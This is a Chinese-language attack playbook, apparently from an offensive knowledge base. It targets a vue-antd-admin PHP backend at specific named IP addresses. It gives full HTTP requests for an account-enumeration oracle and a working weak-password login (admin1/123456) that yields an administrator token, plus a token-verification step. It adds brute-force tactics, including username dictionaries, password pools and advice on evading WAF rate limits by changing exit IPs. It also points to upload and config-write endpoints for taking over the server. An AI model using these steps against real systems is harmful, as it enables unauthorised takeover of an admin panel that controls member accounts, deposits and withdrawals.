# vue-antd-admin 系 PHP 后台 /control 管理端弱口令（admin1/123456）→ 后台会话 token

## 适用对象（指纹）

- 后台前端为 Vue + Ant Design（vue-antd-admin 系），所有后端 API 统一前缀 `/control/`
- 响应统一 JSON：`{"errCode":<int>,"errMsg":"...","data"|"dataSet":...}`
- 未登录访问受保护接口固定回 **36 字节** `{"errCode":-10,"errMsg":"未登陆"}`（是「陆」不是「录」，可作指纹）
- 服务端 nginx + PHP-FPM，未登录请求也会下发 `Set-Cookie: PHPSESSID=...`（与鉴权无关）
- 管理端登录接口：`POST /control/admin/admin/login`（Content-Type: application/json）
- 本例同一应用挂在两个 A 记录上：`202.95.11.240` / `202.95.11.235`，响应逐字节一致；Host/SNI 可用真实域名，也可 IP 字面量直连

## 前置条件

- 目标 443 可达（本机若有 TUN/代理，先做 TEST-NET 负控：`192.0.2.123:443` 应超时 0B，再把目标绕开代理直连）
- **不需要任何既有凭据**、不需要验证码、无账号锁定

## 复现步骤

### 0) 基线校准（必做，排除假响应 / 证明应用正常）

```
GET /control/system/config/get HTTP/1.1
Host: <VHOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131
Connection: close
```

预期 `HTTP/1.1 200 OK`，478B：

```json
{"errCode":0,"errMsg":"ok","data":{"banner1":"/image/6ae450a460a93.png", ...}}
```

负控：

```
GET /control/index/index HTTP/1.1
Host: <VHOST>
Connection: close
```

预期 `200` + **36B**：`{"errCode":-10,"errMsg":"未登陆"}`

### 1) 账号存在性 oracle（顺手确认用户名）

```
POST /control/admin/admin/login HTTP/1.1
Host: <VHOST>
Content-Type: application/json;charset=UTF-8
Accept: application/json, text/plain, */*

{"username":"admin1","type":"account","autoLogin":true,"password":"zzArtx_probe_9f3c"}
```

预期 `200`，**48B**：`{"errCode":-10,"errMsg":"用户名密码错误"}` → 账号存在

而不存在的用户名回 **42B**：`{"errCode":-10,"errMsg":"用户名错误"}`（本实例 md5 `789cebf5d24c3ada3c1a47f527956368`）。
用户名大小写不敏感（`ADMIN` 与 `admin` 同 48B）。**这是零成本的后台账号枚举通道**。

实测对照（同一 body 只换 username）：

| username | 响应 | 判定 |
|---|---|---|
| admin / admin1 / ADMIN | 48B 用户名密码错误 | 存在 |
| administrator / root / operator / webmaster / padadmin / pad / global / superadmin / admin2 / admin12 / admin0 / <随机> | 42B 用户名错误 | 不存在 |

### 2) 弱口令登录（命中点）

```
POST /control/admin/admin/login HTTP/1.1
Host: <VHOST>
Content-Type: application/json;charset=UTF-8
Accept: application/json, text/plain, */*

{"username":"admin1","type":"account","autoLogin":true,"password":"123456"}
```

预期 `HTTP/1.1 200 OK`，79B：

```json
{"errCode":0,"errMsg":"ok","data":{"token":"<REDACTED>"}}
```

前端拿到后写入 `Cookie: Authorization=<token>`，后续请求同时以 `token: <token>` 头携带。

### 3) token 回验（复用时务必补这一步）

```
GET /control/admin/admin/currentUser HTTP/1.1
Host: <VHOST>
token: <token>
Cookie: Authorization=<token>
```

- 返回管理员资料（errCode:0）→ token 有效，接管成立
- 仍回 36B `{"errCode":-10,"errMsg":"未登陆"}` → token 无效或仅前端 mock，**本条不成立**

## 口令池观察（决定怎么打）

- `admin` × 8 组常用口令池（admin123. / admin123 / 888888 / 123456 / 及若干强口令）**全部 48B 失败**
  → 该部署没有用通用默认口令，`admin1` 的 123456 是**账号级**配置的弱口令
- 因此打法上：先对 `admin` 试 ≤5 组常见口令确认无验证码/无锁定，然后**把用户名本身当字典**
  （admin1 / admin2 / admin01 / manager / operator / 站名缩写+数字 …）配合最土的口令池（123456 / 888888 / admin123 / 站点名+年份）

## 判据小结

| 现象 | 结论 |
|---|---|
| `200` + `{"errCode":0,"data":{"token":"..."}}` | 登录成功，取得后台会话 |
| `200` + 48B「用户名密码错误」 | 账号存在、口令错（可继续试，注意配额） |
| `200` + 42B「用户名错误」 | 账号不存在，换用户名 |
| `200` + 36B「未登陆」 | 未带 token / token 失效 |
| 429 / 连接被重置 / 登录页变 WAF 页 | 触发频控或 WAF，降速或换出口 |

## 失败常见原因

1. **裸 IP 直连 404 或落到默认站** —— 必须钉真实 Host/SNI（`--resolve` / 手写 SNI），本实例 IP 字面量也可但 vhost 更稳。
2. **本机 TUN/代理返回假响应** —— 用 raw socket 绑物理网卡（Windows `IP_UNICAST_IF` + `bind`），或 `curl --noproxy '*'` 后再打；务必配 TEST-NET 负控。
3. **把 36B「未登陆」当作接口挂了** —— 那是正常的鉴权返回；登录端点是**白名单**的，回 48B/42B 才说明到了业务逻辑。
4. **只试 admin** —— 本例命中账号是 `admin1`，不是 `admin`；用户名维度也要扩。
5. **拿到 token 就当成功** —— 必须用 `/control/admin/admin/currentUser` 回验，排除前端 mock / 空壳 token。

## 影响

取得后台会话后可管理：会员、充值、提现、订单、产品、系统配置；系统面另有上传
（`/control/system/upload/submit`）与配置写（`/control/system/config/set`），可进一步取服务器权限。
关联：同应用另有两条 `/control` 只读接口未挂鉴权（见知识库
`php-vue-antd-admin-control-config-codenames-unauth`），可先用其零凭据确认系统族。

## 关联产物（本次实测）

`i45047\{padlib.py, login_oracle.py, pwd_pool.py, verify_admin1.py, control240_login.tsv, control240_pwd.tsv, control240_token.txt}`
凭据登记：credential_id=647（admin1 / <REDACTED>）